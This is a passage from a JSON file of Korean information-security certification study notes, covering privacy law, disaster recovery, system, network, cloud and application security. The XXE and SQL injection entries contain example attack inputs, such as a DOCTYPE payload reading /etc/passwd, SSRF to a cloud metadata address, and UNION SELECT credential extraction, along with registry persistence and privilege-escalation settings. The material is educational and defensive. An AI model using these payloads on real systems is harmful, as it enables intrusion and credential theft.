        "• <code>위험 전가 (Transference)</code>: 보험 가입이나 보안 관제 외주를 통해 손실 책임을 제3자에게 이전.",
        "• <code>위험 수용 (Acceptance)</code>: 수용 가능 위험 수준(DOA) 이하의 잔여 위험을 경영진 승인 하에 감수.",
        "<strong>재해복구 목표 지표:</strong>",
        "• <code>RTO (목표 복구 시간)</code>: 재해 발생 후 업무가 정상 복구될 때까지 허용되는 최대 중단 시간.",
        "• <code>RPO (목표 복구 시점)</code>: 재해 발생 시 데이터 손실을 허용할 수 있는 최대 유실 시점.",
        "<strong>재해복구센터 4대 유형:</strong>",
        "• <code>Mirror Site</code>: 주 센터와 동일한 설비를 실시간 동기화 복제. RTO=0에 수렴. 최고 비용.",
        "• <code>Hot Site</code>: 주 센터와 동일 구성으로 대기하며 데이터 준실시간 동기화. RTO 수시간 이내.",
        "• <code>Warm Site</code>: 중요 장비만 구비하고 백업 테이프 등으로 데이터 수동 복구. RTO 수일 이내.",
        "• <code>Cold Site</code>: 기본 공간만 확보하고 장비는 재해 후 조달. RTO 수주 이상 소요. 최저 비용."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "개인정보보호법 고유식별정보 4종 및 안전성 확보조치 기준",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>고유식별정보 4종:</strong> <code>주민등록번호, 여권번호, 운전면허번호, 외국인등록번호</code>. 원칙적 처리 금지이며, 별도 분리 동의 또는 법령의 구체적 근거가 있는 경우만 허용.",
        "• <strong>주민등록번호 암호화 의무:</strong> 인터넷망 및 내부망, PC 등 저장 위치와 무관하게 법적 예외 없이 100% 암호화 저장 강제.",
        "<strong>안전성 확보조치 기준 주요 고시 규정:</strong>",
        "• <code>접속기록 보관 기간</code>: 기본 1년 이상 보관. 단, 5만 명 이상의 정보주체 또는 고유식별정보/민감정보 처리시스템은 <strong>2년 이상</strong> 보관.",
        "• <code>접속기록 정기 점검</code>: 2026. 11. 1. 시행 고시(제2026-9호 제8조 제2항)부터 '월 1회 이상' 숫자 기준이 삭제되어, 접속기록·다운로드 상황을 확인·점검할 주기와 방법, 사후조치절차를 내부 관리계획으로 정해 그에 따라 점검한다(비정상 다운로드·열람 이상징후 탐지).",
        "• <code>비밀번호 작성 규칙</code>: 영문, 숫자, 특수문자 중 3종 이상 조합 시 8자리 이상, 2종 이상 조합 시 10자리 이상.",
        "• <code>물리적 안전조치</code>: 전산실, 자료보관실 등 통제구역 출입기록은 최소 3년 이상 보관."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "개인정보 유출 통지·신고 시한 및 과징금 부과 체계",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>개인정보 유출 통지 및 신고 기준:</strong>",
        "• 개인정보 유출 확인 시 정당한 사유가 없는 한 <strong>72시간 이내</strong>에 정보주체에게 통지하고(법 제34조, 시행령 제39조), 1천 명 이상 유출 시 개인정보보호위원회 또는 KISA에 지체 없이(72시간 이내) 신고한다(시행령 제40조).",
        "• <strong>정보주체 법정 필수 5대 통지 항목:</strong>",
        "1. 유출된 개인정보의 항목",
        "2. 유출된 시점과 그 경위",
        "3. 유출로 인해 발생할 수 있는 피해를 최소화하기 위하여 정보주체가 취할 수 있는 방법",
        "4. 개인정보처리자의 대응조치 및 피해 구제절차",
        "5. 정보주체에게 피해가 발생한 경우 신고 등을 접수할 수 있는 담당부서 및 연락처",
        "<strong>과징금 상한(2026. 11. 기준):</strong> 기본은 전체 매출액의 <strong>3% 이하</strong>(매출액 산정 곤란 시 20억원 이하)이고(법 제64조의2 제1항), 위반행위와 관련 없는 매출액은 사업자 입증으로 제외한다(제3항). 2026. 9. 11. 시행 개정으로 ① 3년 내 같은 유형 재범(고의·중과실) ② 고의·중과실로 피해 정보주체 1천만 명 이상 ③ 시정조치 명령 불이행으로 유출등 발생 중 하나면 <strong>10% 이하(매출액 산정 곤란 시 50억원)</strong> 가중 상한이 적용된다(제2항). 10%는 모든 위반에 열리는 상한이 아니라 3가지 가중 요건을 갖출 때만 적용되는 예외다."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "CISO 지정 및 겸직 금지 요건 / ISMS-P 인증 제도",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>CISO(정보보호최고책임자) 겸직 금지 의무:</strong>",
        "• 자산총액 1조 원 이상 또는 ISMS 의무대상자 중 정보통신서비스 부문 자산 1천억 원 이상 및 매출 1천억 원 이상인 중대형 기업은 CISO의 타 직무(CIO, IT개발, 경영 등) 겸직을 법적으로 엄격히 금지함 (전임 CISO 지정 의무).",
        "<strong>ISMS-P 인증 기준 체계 (총 102개 인증기준):</strong>",
        "• <code>1영역 관리체계 수립 및 운영 (16개)</code>: 경영진 참여, 위험관리, 정책 수립 등.",
        "• <code>2영역 보호대책 요구사항 (64개)</code>: 자산 관리, 접근 통제, 암호화, 시스템 개발, 물리 보안 등.",
        "• <code>3영역 개인정보 처리단계별 요구사항 (22개)</code>: 수집, 이용·제공, 파기, 정보주체 권리 보장 등."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "재해복구 목표지표(RTO·RPO·MTD) 및 DR센터 4유형·백업 방식",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>복구 목표지표:</strong> <code>RTO</code>(Recovery Time Objective, 재해 후 업무를 복구해야 하는 허용 최대 시간) · <code>RPO</code>(Recovery Point Objective, 허용 가능한 최대 데이터 유실 시점) · <code>MTD</code>(Maximum Tolerable Downtime, 업무 중단 허용 한계). 관계는 <code>RTO ≤ MTD</code>, RPO가 0에 가까우면 실시간 동기 복제가 필요.",
        "<strong>복구 수준 설계:</strong> RTO가 짧을수록 비용이 기하급수적으로 증가하므로 BIA(업무영향분석)로 업무별 등급을 정하고 차등 설계. RPO는 백업 주기(증분 주기)로 결정.",
        "<strong>DR센터 4유형:</strong> <code>미러 사이트</code>(주센터와 동시 운영, RTO≈0, 비용 최고) → <code>핫 사이트</code>(전산 장비·데이터 상시 대기, 수시간 내 복구) → <code>웜 사이트</code>(장비 일부·데이터 주기적 반영, 수일) → <code>콜드 사이트</code>(공간만 확보, 장비 반입·설치로 수주~수개월).",
        "<strong>가용성 지표:</strong> 가용성 = <code>MTBF / (MTBF + MTTR)</code>. MTBF(평균 고장 간격)를 높이고 MTTR(평균 복구 시간)을 낮추는 것이 핵심. 이중화는 단일 실패점(SPOF) 제거가 목적.",
        "<strong>RAID 수준:</strong> <code>RAID 0</code>(스트라이프, 성능↑ 무결성 없음), <code>RAID 1</code>(미러, 2배 비용), <code>RAID 5</code>(분산 패리티, 디스크 1개 고장 허용), <code>RAID 6</code>(이중 패리티, 2개 허용), <code>RAID 10</code>(미러+스트라이프, 성능·복구성 우수). RAID는 이중화일 뿐 백업이 아님.",
        "<strong>백업 방식:</strong> <code>전체(Full)</code> / <code>차등(Differential)</code>(마지막 전체 백업 이후 변경분 — 복구 시 전체+최근 차등 2개) / <code>증분(Incremental)</code>(마지막 백업 이후 변경분 — 복구 시 전체+모든 증분 필요). 증분은 백업이 빠르고 용량이 작지만 복구가 느리고, 차등은 반대.",
        "<strong>3-2-1 규칙:</strong> 최소 3개의 사본, 2종 이상의 매체, 1개는 오프사이트(물리적 격리) 보관. 랜섬웨어 대응을 위해 오프라인·불변(WORM) 백업과 복구 리허설 필수.",
        "<strong>복구 계획 수립 절차:</strong> BIA → 위험 평가 → 복구 전략·대안 사이트 선정 → BCP/DRP 문서화 → 시험·훈련 → 유지보수. 시험 방법은 체크리스트 → 워크스루 → 시뮬레이션 → 병행(Parallel) → 완전 중단(Failover) 순으로 현실성과 위험이 커짐."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "개인정보 파기 기준·방법 및 가명정보 처리 절차",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>파기 사유:</strong> 보유기간 경과, 처리 목적 달성, 정보주체의 동의 철회, 법령상 파기 요구. 파기 사유가 발생한 날로부터 <strong>5일 이내</strong>에 파기(정당한 사유가 없는 한 지체 없이).",
        "<strong>파기 방법:</strong> 종이 문서는 <code>분쇄 또는 소각</code>, 전자적 파일은 <code>복원이 불가능한 방법</code>으로 영구 삭제(디가우징·물리적 파괴·안전한 덮어쓰기). 파기 결과는 개인정보파기 관리대장에 기록·관리.",
        "<strong>법령상 보존 예외:</strong> 다른 법령에 따라 보존해야 하는 경우 해당 개인정보를 <code>다른 개인정보와 분리</code>하여 보관(전자상거래법 5년, 통신비밀보호법 3개월 등). 분리 보관 시에도 접근통제·암호화 적용.",
        "<strong>가명정보 개념:</strong> 추가 정보 없이는 특정 개인을 알아볼 수 없도록 처리한 정보. 통계 작성, 과학적 연구, 공익적 기록보존 목적으로 정보주체 동의 없이 처리 가능(가명정보에 해당하는지 판단은 결합 가능성 기준).",
        "<strong>가명정보 결합 절차:</strong> 결합 신청 → <code>결합전문기관</code>(한국인터넷진흥원·통계청 등)의 적정성 검토 → 결합 키 관리 → 반출 심사 → 반출. 가명정보는 특정 개인을 알아보기 위한 목적으로 처리 금지.",
        "<strong>정보주체 권리:</strong> 열람, 정정·삭제, 처리정지, 전송요구(개인정보 전송요구권). 14세 미만 아동은 법정대리인 동의 필요. 정보주체는 언제든 동의를 철회할 수 있음.",
        "<strong>개인정보 처리방침:</strong> 처리 목적·항목·보유기간·제3자 제공·위탁·파기 방법·정보주체 권리·보호책임자 등을 공개해야 하며, 변경 시 사전 공지(최소 7일, 정보주체에게 불리한 변경은 30일)."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "윈도우 레지스트리 구조·로컬 보안 정책·계정 잠금 정책",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>레지스트리 5대 루트 키:</strong> HKLM(시스템 전역 정책), HKCU(현재 사용자 프로필), HKCR(파일 확장자 연결), HKU(모든 사용자), HKCC(하드웨어 임시 정보). 실체 파일은 <code>%SystemRoot%\\System32\\config</code>의 SAM·SECURITY·SOFTWARE·SYSTEM 하이브이며, 관리자도 실행 중에는 직접 편집할 수 없고 <code>regedit</code>의 하이브 로드 또는 <code>reg save</code>로만 추출된다.",
        "<strong>악성코드가 즐겨 쓰는 자동실행 키:</strong> <code>HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run</code>, <code>RunOnce</code>, <code>Winlogon\\Userinit</code>, <code>Image File Execution Options</code>(디버거 하이재킹). 서비스 등록은 <code>HKLM\\SYSTEM\\CurrentControlSet\\Services</code>에서 이루어지므로 점검 대상 1순위.",
        "<strong>계정 정책(secpol.msc → 보안 설정 → 계정 정책):</strong> 암호 최소 길이 8자 이상, 암호 복잡성 사용, 최대 사용 기간 90일(또는 60일), 최근 암호 기억 24개, 최소 사용 기간 1일. KISA 서버 취약점 점검 기준과 동일한 수치.",
        "<strong>계정 잠금 정책:</strong> 잠금 임계값 5회 이하, 잠금 기간 30분 이상, 잠금 카운터 재설정 30분 이상. 임계값을 1~2회로 과도하게 낮추면 타인이 계정을 고의로 잠그는 <strong>계정 잠금 DoS</strong>에 노출되므로 5회 전후가 표준.",
        "<strong>감사 정책(auditpol):</strong> 로그온 감사 성공 4624 / 실패 4625, 명시적 자격증명 4648(원격 실행 정황), 특수 권한 할당 4672, 계정 생성 4720·삭제 4726, 그룹 추가 4732, 감사 로그 삭제 1102. <code>auditpol /get /category:*</code>로 현재 설정 전수 확인, <code>secedit /export /cfg policy.inf</code>로 정책 백업.",
        "<strong>위험 레지스트리 설정:</strong> 자동 로그온 <code>Winlogon\\DefaultPassword</code> 평문 저장, <code>AlwaysInstallElevated=1</code>(일반 사용자도 MSI 설치 시 SYSTEM 권한 → 권한 상승), 익명 SID 변환 허용 <code>RestrictAnonymous=0</code>, SMB 서명 미사용 <code>RequireSecuritySignature=0</code>.",
        "<strong>권한 모델:</strong> 공유 권한(최대 Full Control)과 NTFS ACL(17개 세부 권한) 중 <strong>더 제한적인 쪽이 최종 적용</strong>. 상속 차단 후 <code>icacls</code>로 명시 ACE 부여, <code>Everyone</code>·<code>Users</code>의 쓰기 권한은 제거 원칙."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "리눅스 강제접근통제(SELinux·AppArmor)와 샌드박스 격리",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>DAC vs MAC:</strong> DAC(파일 소유자·권한 비트)는 root가 모든 통제를 우회할 수 있다는 한계가 있어, 커널이 정책으로 판단하는 MAC을 병행한다. root도 SELinux 정책을 위반하면 <strong>Permission denied</strong>가 발생한다.",
        "<strong>SELinux 3모드:</strong> <code>enforcing</code>(위반 차단+로그), <code>permissive</code>(차단 없이 로그만, 정책 개발용), <code>disabled</code>(커널 기능 자체 미동작). 확인 <code>getenforce</code>, 임시 전환 <code>setenforce 0</code>, 영구 설정 <code>/etc/selinux/config</code>의 <code>SELINUX=</code>.",
        "<strong>보안 컨텍스트 4요소:</strong> <code>user:role:type:level</code> (예: system_u:object_r:httpd_sys_content_t:s0). 실무에서 실제 판단 기준은 <strong>type</strong>이며, <code>ls -Z</code>로 확인, <code>chcon -t</code>로 임시 변경, <code>semanage fcontext -a -t</code> + <code>restorecon -Rv</code>로 영구 규칙 적용.",
        "<strong>정책 유형:</strong> targeted(기본, 네트워크 데몬만 제한), minimum(최소), mls(군사용 다중등급). 부울 설정은 <code>getsebool -a</code>, <code>setsebool -P httpd_can_network_connect on</code>(-P는 재부팅 후 유지).",
        "<strong>거부 로그 추적:</strong> <code>/var/log/audit/audit.log</code>의 AVC denied 메시지를 <code>ausearch -m avc -ts recent</code>, <code>sealert -a</code>로 분석. 웹 루트에 파일을 옮긴 뒤 403이 뜨는 전형적 원인이 컨텍스트 불일치다.",
        "<strong>AppArmor:</strong> 경로 기반 프로파일(<code>/etc/apparmor.d/</code>)로 SELinux보다 문법이 단순. <code>aa-status</code>(적용 현황), <code>aa-enforce</code>/<code>aa-complain</code>(모드 전환), <code>aa-genprof</code>(프로파일 생성).",
        "<strong>샌드박스 격리 기법:</strong> <code>chroot</code>(루트 디렉터리 변경, 단 root 권한 프로세스는 탈출 가능), namespace(pid·net·mnt·user 격리)+cgroup(자원 제한) 조합이 컨테이너의 기반, seccomp로 시스템 콜 화이트리스트 적용, <code>systemd</code>의 PrivateTmp·ProtectSystem 지시자.",
        "<strong>마운트 옵션 강화:</strong> <code>/etc/fstab</code>에 <code>nosuid</code>(SetUID 무시), <code>noexec</code>(실행 차단), <code>nodev</code>(장치 파일 무시), <code>ro</code>. /tmp·/var/tmp·/home을 별도 파티션으로 분리하고 nosuid·noexec를 적용하는 것이 KISA 권고."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "악성코드 7대 유형·감염 경로·탐지 기법과 랜섬웨어 대응",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>바이러스 vs 웜:</strong> 바이러스는 숙주 파일·부트섹터·매크로에 기생해 사용자 실행 시 전파, 웜은 숙주 없이 스스로 네트워크를 통해 전파. 대표 웜: 슬래머(SQL Server 1434/UDP), 블래스터(RPC 135), 코드레드(IIS 80), 님다(다중 벡터).",
        "<strong>트로이목마·백도어:</strong> 정상 프로그램으로 위장해 설치되며 원격 제어(백도어), 정보 유출, 추가 악성코드 다운로드 기능. 서버형(RAT)·클라이언트형·프락시형으로 분류.",
        "<strong>랜섬웨어:</strong> 파일을 암호화한 뒤 복호화 대가를 요구. 워너크라이(2017, SMB 445/MS17-010 이터널블루)처럼 취약점으로 자체 전파하는 웜형, 최근에는 <strong>이중 갈취</strong>(암호화 + 탈취 데이터 공개 협박)와 서비스형(RaaS) 모델이 표준.",
        "<strong>그 외 유형:</strong> 루트킷(커널 LKM·부트킷으로 프로세스·파일·포트 은닉), 스파이웨어·키로거, 애드웨어, 논리폭탄(특정 날짜·조건 트리거), 봇(좀비)·다운로더, 파일리스 악성코드(PowerShell·WMI·레지스트리 상주).",
        "<strong>감염 경로:</strong> 악성 첨부·URL 메일(피싱), 웹 드라이브바이 다운로드, 공급망(정품 업데이트·오픈소스 패키지), P2P·불법 SW, USB 자동실행(autorun.inf), 원격접속 취약 계정(RDP 3389 무차별 대입).",
        "<strong>탐지 3계열:</strong> 시그니처(알려진 해시·패턴, 오탐 낮고 신종 미탐), 휴리스틱·행위기반(API 호출·파일 암호화 대량 발생 등 행위 판단), 샌드박스(가상 환경 실행 관찰). EDR은 프로세스 계보·네트워크 연결·레지스트리 변경을 상시 수집해 탐지·차단·롤백을 수행.",
        "<strong>랜섬웨어 대응:</strong> ① 네트워크 즉시 격리 ② 감염 단말 전원 유지(메모리 증거 보존) 및 이미지 백업 ③ <code>3-2-1 백업</code>(사본 3, 매체 2, 오프라인 1) 확인 후 복구 ④ 복구 전 백업 무결성·랜섬웨어 잔존 검사 ⑤ 복호화 도구 배포 여부 확인 후 신고(KISA 118).",
        "<strong>사후 조치:</strong> 침입 경로(IOC) 분석 → 취약점 패치 → 계정·권한 재설정 → 재발방지 대책 문서화. 백업은 반드시 <strong>복구 모의훈련</strong>까지 수행해야 실효가 있다."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "가상화·클라우드·컨테이너 보안과 책임분담모델",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>가상화 위협:</strong> 하이퍼바이저 취약점을 악용한 <strong>VM 이스케이프</strong>(게스트 → 호스트 권한 획득), VM 스프롤(방치된 가상머신), 스냅샷·템플릿 이미지에 남은 계정·키, 가상 스위치 트래픽 도청.",
        "<strong>클라우드 책임분담모델:</strong> IaaS는 고객이 OS·미들웨어·애플리케이션·데이터까지, PaaS는 애플리케이션·데이터, SaaS는 데이터·계정·권한을 책임진다. 물리·네트워크·하이퍼바이저는 사업자 책임 — 경계를 오해하면 <strong>설정 오류</strong>가 곧 유출 사고가 된다.",
        "<strong>대표 클라우드 사고 원인:</strong> 공용 스토리지(S3 버킷) 공개 설정, 과도한 IAM 권한(<code>*:*</code>), 액세스 키 하드코딩, 메타데이터 서비스(169.254.169.254) SSRF 악용, 보안그룹 0.0.0.0/0 허용, 로그 미수집.",
        "<strong>컨테이너 격리:</strong> 리눅스 namespace(프로세스·네트워크·마운트·사용자) + cgroup(CPU·메모리)로 격리하며 VM보다 격리 강도가 약하다. root로 실행되는 컨테이너, <code>--privileged</code>, 호스트 디렉터리 마운트는 탈출 위험.",
        "<strong>이미지·파이프라인 보안:</strong> 공식 이미지 사용 및 digest 고정, 취약 패키지 스캔(Trivy·Grype), 최소 베이스 이미지(distroless), 이미지 서명·검증, CI/CD 시크릿 분리, IaC 스캔(Terraform <code>tfsec</code>).",
        "<strong>쿠버네티스 설정:</strong> RBAC 최소 권한(ClusterRole 광범위 부여 금지), NetworkPolicy로 네임스페이스 간 통신 차단, Secret은 etcd 암호화 및 외부 KMS 연동, <code>kubelet</code> 익명 인증 비활성, CIS Benchmark 점검.",
        "<strong>점검 도구·기준:</strong> CSPM(설정 오류 상시 점검), CWPP(워크로드 보호), CIS Benchmark, CSA CCM. 국내는 클라우드 보안인증(CSAP)과 ISMS-P의 가상화·클라우드 기준을 함께 본다."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "ARP 스푸핑·DNS 캐시 포이즈닝 등 스푸핑/스니핑 공격과 대응",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>ARP 동작 원리:</strong> 요청은 브로드캐스트, 응답은 유니캐스트이며 <strong>응답을 받지 않은 상태에서도 갱신</strong>(무상태)한다. 이 구조적 결함이 ARP 스푸핑의 근본 원인이다.",
        "<strong>ARP 스푸핑:</strong> 게이트웨이 IP에 공격자 MAC을 매핑한 위조 ARP Reply를 지속 송신해 피해자 트래픽을 자신을 경유시킨다(MITM). 이후 스니핑·세션 하이재킹·SSL Stripping으로 확장된다.",
        "<strong>탐지·대응:</strong> <code>arp -a</code>에서 동일 MAC이 서로 다른 IP에 매핑되는지 확인, <code>arpwatch</code>·XArp 경보, 정적 ARP 등록(<code>arp -s</code>), 스위치의 <strong>DAI(Dynamic ARP Inspection)</strong> + DHCP Snooping 신뢰 포트 설정, 포트 보안(sticky MAC), 중요 구간 암호화(IPSec·TLS).",
        "<strong>DNS 캐시 포이즈닝:</strong> 재귀 질의의 TXID(16bit)와 소스 포트를 추측해 위조 응답을 먼저 주입, 캐시를 오염시켜 다수 사용자를 악성 사이트로 유도(Kaminsky 공격, 2008).",
        "<strong>DNS 대응:</strong> DNSSEC(응답 서명·무결성 검증), 무작위 소스 포트·TXID, 0x20 인코딩(질의 이름 대소문자 무작위화), 응답률 제한(RRL), 외부·내부 DNS 분리, 재귀 질의 제한(<code>allow-recursion</code>), DNS over HTTPS/TLS.",
        "<strong>DNS 악용 공격:</strong> DNS 터널링(iodine·dnscat2, TXT·NULL 레코드로 데이터 은닉), DNS 증폭·반사(ANY·DNSSEC 레코드, 53/UDP 스푸핑), Fast Flux·DGA(도메인 자동 생성으로 C&C 은닉), 타이포스쿼팅.",
        "<strong>스니핑:</strong> NIC를 무차별(Promiscuous) 모드로 전환해 동일 세그먼트 패킷을 도청. 허브 환경에서는 즉시 가능하지만 스위치 환경에서는 <strong>MAC 플러딩이나 ARP 스푸핑이 선행</strong>되어야 한다. 대응은 스위치 포트 미러링 통제, 암호화 통신(SSH·TLS·IPSec), 스니핑 탐지 도구(ARPWatch·Snort 룰).",
        "<strong>스푸핑 계열 정리:</strong> IP 스푸핑(반사·증폭 공격, TCP는 3-way 핸드셰이크 때문에 세션 탈취 불가), MAC 스푸핑, 이메일 스푸핑(SPF·DKIM·DMARC로 대응), 웹 스푸핑(클릭재킹)."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "라우팅 프로토콜 보안(BGP·OSPF)과 L2 스위치 보안",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>OSPF 기본:</strong> 링크상태 라우팅, Hello 패킷 224.0.0.5(DR/BDR은 224.0.0.6), Area 0이 백본이며 타 Area는 반드시 Area 0 경유. 관리거리 110, 프로토콜 번호 89.",
        "<strong>OSPF 보안:</strong> <code>area 0 authentication message-digest</code>로 MD5/SHA 인증(평문 인증은 스니핑에 취약), <code>passive-interface</code>로 사용자 구간 광고 차단, 라우터 ID 고정, 인접 라우터에만 Update 허용, 필요 시 가상링크 최소화.",
        "<strong>BGP 위협:</strong> TCP 179 기반, AS-PATH로 최적 경로를 판단하므로 <strong>위조 AS-PATH를 앞세운 경로 하이재킹</strong>, 상위 ISP로 사설 경로를 누출하는 route leak, 세션 재설정 유발 DoS가 대표적.",
        "<strong>BGP 보안:</strong> RPKI(ROA로 발신 AS·prefix 검증) + ROV, prefix-list·filter-list, 최대 prefix 수 제한(<code>maximum-prefix</code>), TTL Security(GTSM, 255 고정), TCP MD5, <code>bgp dampening</code>으로 플래핑 억제.",
        "<strong>L2 위협 1 — MAC 플러딩:</strong> 위조 출발 MAC을 대량 학습시켜 CAM 테이블을 포화시킨다. 스위치가 미지 목적지 패킷을 모든 포트로 <strong>플러딩(hub처럼 동작)</strong>해 스니핑이 가능해진다. 대응: <code>switchport port-security maximum 3</code>, <code>violation shutdown</code>.",
        "<strong>L2 위협 2 — VLAN 호핑:</strong> 스위치 간 링크를 trunk로 협상시키는 Switch Spoofing(DTP), 이중 802.1Q 태그를 붙이는 Double Tagging으로 다른 VLAN에 접근. 대응: 미사용 포트 <code>switchport mode access</code>, <code>switchport nonegotiate</code>, native VLAN을 사용하지 않는 ID로 변경.",
        "<strong>L2 위협 3 — STP 루트 하이재킹:</strong> 우선순위가 낮은(0) BPDU를 위조 송신해 자신을 루트 브리지로 선출시키고 전 트래픽을 경유시킨다. 대응: <code>spanning-tree bpduguard enable</code>(사용자 포트 BPDU 수신 시 차단), <code>root guard</code>(상위 포트의 우수 BPDU 차단).",
        "<strong>기타 L2 통제:</strong> DHCP Snooping(위조 DHCP 서버 차단), IP Source Guard(출발지 IP·MAC 검증), ARP Inspection, 802.1X 포트 인증, NAC로 미등록 단말 격리."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "무선랜 인증 체계(802.1X·EAP·RADIUS)와 무선 침해 대응",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>무선 3대 구성요소:</strong> STA(단말) — AP(인증자/Authenticator) — <strong>RADIUS(인증서버, UDP 1812 인증/1813 과금)</strong>. 802.1X는 이 3자 구조로 포트 기반 인증을 수행하며, 인증 전에는 EAPOL 트래픽 외 차단(Controlled Port).",
        "<strong>EAP 프로토콜 비교:</strong> EAP-MD5(단방향·해시만, 취약), LEAP(시스코 독자, MS-CHAPv2 사전공격에 취약), <strong>EAP-TLS(서버·클라이언트 상호 인증서, 가장 강력하나 인증서 배포 부담)</strong>, PEAP(서버 인증서로 TLS 터널을 만든 뒤 내부 MS-CHAPv2 인증), EAP-TTLS(터널 내 다양한 레거시 인증 허용).",
        "<strong>WPA2 4-Way Handshake:</strong> PSK(또는 802.1X 결과)인 PMK로 ANonce·SNonce·MAC 주소를 섞어 PTK를 유도하고, 마지막에 GTK를 전달·MIC 검증. <strong>KRACK(2017)</strong>은 이 핸드셰이크의 키 재설치 취약점으로 패치가 필요하다.",
        "<strong>WPA3:</strong> SAE(Dragonfly)로 오프라인 사전공격을 무력화하고, 개방형 망에서도 OWE로 암호화, 192bit Suite-B(Enterprise) 지원, 관리프레임 보호(802.11w) 기본 적용.",
        "<strong>무선 침해 유형:</strong> War Driving(대역 스캔), Evil Twin(동일 SSID 위장 AP로 피싱), Rogue AP(내부에 무단 설치), <strong>Deauth Flood</strong>(관리프레임 위조로 연결 강제 종료 후 가짜 AP 유도), WPS PIN 무차별 대입, PMKID 캡처를 통한 오프라인 크래킹.",
        "<strong>무선 대응:</strong> WPA3 또는 WPA2-AES(CCMP) 강제, TKIP·WEP 비활성, WPS OFF, RADIUS 기반 EAP-TLS/PEAP, <strong>WIPS</strong>로 비인가 AP·Deauth 공격 탐지, 802.11w 관리프레임 보호, SSID 은닉은 보안 대책이 아님(스캔으로 쉽게 노출).",
        "<strong>게스트망 분리:</strong> 사내망과 VLAN·정책을 분리하고, 캡티브 포털은 인증 우회 취약점에 주의하며, IoT 구간은 별도 SSID·별도 VLAN으로 격리한다."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "XXE(XML 외부 엔티티) 공격 원리와 파서별 방어 설정",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>원리:</strong> XML 파서가 DOCTYPE 내부의 외부 엔티티(SYSTEM) 선언을 처리하는 기능을 악용한다. <code>&lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM \"file:///etc/passwd\"&gt;]&gt;&lt;foo&gt;&amp;xxe;&lt;/foo&gt;</code>처럼 선언 후 참조하면 응답에 파일 내용이 반영된다.",
        "<strong>3대 영향:</strong> ① 로컬 파일 읽기(설정·키·계정 파일) ② <strong>SSRF</strong>(<code>http://169.254.169.254/</code> 클라우드 메타데이터 조회, 내부망 스캔) ③ Billion Laughs(엔티티 재귀 확장으로 메모리 고갈 → DoS).",
        "<strong>블라인드 XXE(OOB):</strong> 응답에 결과가 보이지 않을 때 외부 DTD를 공격자 서버에 두고 <code>%</code> 파라미터 엔티티로 파일 내용을 아웃오브밴드 채널로 전송한다. <code>ftp</code>/<code>http</code> 스킴과 DNS 질의가 유출 경로로 쓰인다.",
        "<strong>Java 방어:</strong> <code>DocumentBuilderFactory</code>에 <code>setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true)</code>, <code>external-general-entities</code>/<code>external-parameter-entities</code> false, <code>XMLConstants.FEATURE_SECURE_PROCESSING</code> true. JAXB·SOAP 라이브러리도 동일 설정 필요.",
        "<strong>언어별 방어:</strong> PHP는 libxml2 2.9 이상에서 <code>libxml_disable_entity_loader(true)</code>(PHP 8부터 기본 비활성), .NET은 <code>XmlReaderSettings.DtdProcessing = Prohibit</code>·<code>XmlResolver = null</code>, Python은 <code>defusedxml</code> 또는 lxml <code>resolve_entities=False</code>.",
        "<strong>근본 대책:</strong> XML 대신 JSON 사용, DTD·외부 스키마 참조 금지, XSD 기반 화이트리스트 검증, 파서 라이브러리 최신화. WAF는 인코딩·중첩 우회로 일부만 방어하므로 근본 대책이 아니다.",
        "<strong>유사 취약점 비교:</strong> <strong>SSRF</strong>는 서버가 임의 URL로 요청하는 취약점(내부망·메타데이터 접근), <strong>SSTI</strong>는 템플릿 엔진에 사용자 입력이 코드로 삽입되는 취약점, <strong>XPath Injection</strong>은 XPath 질의 조작으로 인증 우회. 셋 다 '입력이 해석기로 전달되는 경계' 문제라는 공통점이 있다."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "SQL Injection 고급 유형(Blind·Time-based·2차)과 DB별 우회·방어",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>Error-based:</strong> <code>' AND 1=1 --</code> 등으로 오류 메시지에 DB 정보를 노출. MySQL <code>extractvalue()</code>·<code>updatexml()</code>, MSSQL <code>convert(int, @@version)</code>로 버전·테이블명을 뽑는다.",
        "<strong>Union-based:</strong> <code>ORDER BY n</code>으로 컬럼 수를 맞춘 뒤 <code>UNION SELECT null, username, password FROM users</code>로 데이터를 한 번에 추출. 컬럼 타입이 맞아야 출력된다.",
        "<strong>Blind(Boolean):</strong> 응답 내용 대신 참/거짓 차이(정상 페이지 vs 빈 페이지)로 한 글자씩 추론. <code>SUBSTRING()</code>·<code>ASCII()</code>와 함께 사용.",
